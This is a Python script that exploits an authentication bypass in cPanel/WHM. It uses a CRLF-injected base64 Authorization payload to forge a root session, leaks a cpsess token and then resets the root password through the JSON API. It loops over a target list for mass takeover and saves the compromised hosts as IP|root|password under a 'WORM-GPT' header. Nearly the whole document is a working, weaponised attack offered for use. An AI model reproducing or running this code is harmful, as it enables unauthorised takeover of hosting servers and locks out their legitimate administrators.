#!/usr/bin/env python3

import argparse
import base64
import json
import re
import sys
import urllib.parse
import requests
import urllib3
import time
from datetime import datetime

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

PAYLOAD_B64 = (
    "cm9vdDp4DQpzdWNjZXNzZnVsX2ludGVybmFsX2F1dGhfd2l0aF90aW1lc3RhbXA9OTk5"
    "OTk5OTk5OQ0KdXNlcj1yb290DQp0ZmFfdmVyaWZpZWQ9MQ0KaGFzcm9vdD0x"
)

def parse_target(url):
    u = urllib.parse.urlsplit(url.rstrip("/"))
    return u.scheme, u.hostname, u.port or 2087

def discover_canonical_host(scheme, host, port):
    try:
        r = requests.get(
            f"{scheme}://{host}:{port}/openid_connect/cpanelid",
            verify=False,
            allow_redirects=False,
            headers={"Connection": "close"},
            timeout=10,
        )
    except Exception as e:
        return None
    loc = r.headers.get("Location", "")
    m = re.match(r"^https?://([^:/]+)", loc)
    if m:
        return m.group(1)
    return host

def make_session():
    s = requests.Session()
    s.verify = False
    return s

def http(s, method, scheme, host, port, canonical, path, **kw):
    headers = kw.pop("headers", {})
    headers.setdefault("Host", f"{canonical}:{port}")
    headers.setdefault("Connection", "close")
    return s.request(
        method,
        f"{scheme}://{host}:{port}{path}",
        headers=headers,
        allow_redirects=False,
        **kw,
    )

def exploit_and_reset(target_url, new_password):
    """Exploit single target and reset password, return (success, ip, password, error)"""
    print(f"\n[*] Processing: {target_url}")
    
    scheme, host, port = parse_target(target_url)
    canonical = discover_canonical_host(scheme, host, port)
    if not canonical:
        print(f"[-] Failed to discover hostname")
        return False, None, None, "Host discovery failed"
    
    s = make_session()
    
    # Stage 1 - Preauth
    print("[1] minting a preauth session...")
    r = http(s, "POST", scheme, host, port, canonical,
             "/login/?login_only=1",
             data={"user": "root", "pass": "wrong"})
    
    cookie_value = None
    for k, v in r.raw.headers.items():
        if k.lower() == "set-cookie" and v.startswith("whostmgrsession="):
            cookie_value = v.split("=", 1)[1].split(";", 1)[0]
            cookie_value = urllib.parse.unquote(cookie_value)
            break
    
    if not cookie_value:
        return False, host, None, "No session cookie"
    
    if "," in cookie_value:
        session_base = cookie_value.split(",", 1)[0]
    else:
        session_base = cookie_value
    print(f"    session base = {session_base[:30]}...")
    
    # Stage 2 - CRLF injection
    print("[2] sending the CRLF injection...")
    cookie_enc = urllib.parse.quote(session_base)
    r = http(s, "GET", scheme, host, port, canonical, "/",
             headers={
                 "Authorization": f"Basic {PAYLOAD_B64}",
                 "Cookie": f"whostmgrsession={cookie_enc}",
             })
    
    loc = r.headers.get("Location", "")
    m = re.search(r"/cpsess\d{10}", loc)
    if not m:
        return False, host, None, "No token leaked"
    token = m.group(0)
    print(f"    token = {token}")
    
    # Stage 3 - Propagate
    print("[3] firing do_token_denied...")
    cookie_enc = urllib.parse.quote(session_base)
    r = http(s, "GET", scheme, host, port, canonical, "/scripts2/listaccts",
             headers={"Cookie": f"whostmgrsession={cookie_enc}"})
    print(f"    HTTP {r.status_code}")
    
    # Stage 4 - Verify
    print("[4] verifying WHM root...")
    cookie_enc = urllib.parse.quote(session_base)
    r = http(s, "GET", scheme, host, port, canonical,
             f"{token}/json-api/version",
             headers={"Cookie": f"whostmgrsession={cookie_enc}"})
    
    if r.status_code != 200 and '"version"' not in r.text:
        return False, host, None, "Auth bypass failed"
    
    print("[+] Auth bypass successful!")
    
    # Reset password
    print(f"[*] Changing root password to: {new_password}")
    cookie_enc = urllib.parse.quote(session_base)
    qs = f"api.version=1&user=root&password={urllib.parse.quote(new_password)}"
    path = f"{token}/json-api/passwd?{qs}"
    r = http(s, "GET", scheme, host, port, canonical, path,
             headers={"Cookie": f"whostmgrsession={cookie_enc}"})
    
    if r.status_code == 200:
        print(f"[+] SUCCESS! Password changed to: {new_password}")
        return True, host, new_password, None
    else:
        return False, host, None, f"HTTP {r.status_code}"

def save_results(success_list, output_file):
    """Simpan hasil sukses ke file dengan format ip|user|password"""
    with open(output_file, 'w') as f:
        f.write("# WORM-GPT WHM Password Reset Results\n")
        f.write(f"# Date: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("# Format: IP|USER|PASSWORD\n")
        f.write("#" + "="*50 + "\n\n")
        for item in success_list:
            f.write(f"{item['ip']}|root|{item['password']}\n")
    print(f"\n[+] Results saved to {output_file} ({len(success_list)} entries)")

def main():
    parser = argparse.ArgumentParser(description='watchTowr - Mass Password Reset + Save Results')
    parser.add_argument("--target", help="Single target URL")
    parser.add_argument("--list", help="File with list of targets")
    parser.add_argument("--password", required=True, help="New root password")
    parser.add_argument("--delay", type=int, default=2, help="Delay between targets (seconds)")
    parser.add_argument("--output", default="reset_success.txt", help="Output file for successful resets")
    
    args = parser.parse_args()
    
    targets = []
    if args.target:
        targets = [args.target]
    elif args.list:
        with open(args.list, 'r') as f:
            targets = [line.strip() for line in f if line.strip()]
    else:
        print("[!] Please specify --target or --list")
        sys.exit(1)
    
    print(f"\n[*] Total targets: {len(targets)}")
    print(f"[*] New password: {args.password}")
    print(f"[*] Delay: {args.delay}s")
    print(f"[*] Output file: {args.output}\n")
    
    success_list = []
    failed_list = []
    
    for i, target in enumerate(targets, 1):
        print(f"\n{'='*60}")
        print(f"[{i}/{len(targets)}] {target}")
        print('='*60)
        
        success, ip, pwd, error = exploit_and_reset(target, args.password)
        
        if success:
            success_list.append({
                "ip": ip,
                "password": pwd,
                "target": target
            })
            print(f"[+] SUCCESS: {ip}")
        else:
            failed_list.append({"target": target, "error": error})
            print(f"[-] FAILED: {target} - {error}")
        
        time.sleep(args.delay)
    
    # Save results
    if success_list:
        save_results(success_list, args.output)
    
    # Summary
    print(f"\n{'='*60}")
    print(f"SUMMARY")
    print(f"{'='*60}")
    print(f"[+] SUCCESS: {len(success_list)}")
    print(f"[-] FAILED: {len(failed_list)}")
    print(f"[*] Results saved to: {args.output}")
    
    # Print success list
    if success_list:
        print(f"\n{'='*60}")
        print("SUCCESSFUL RESETS (IP|USER|PASSWORD)")
        print('='*60)
        for item in success_list:
            print(f"{item['ip']}|root|{item['password']}")

if __name__ == "__main__":
    main()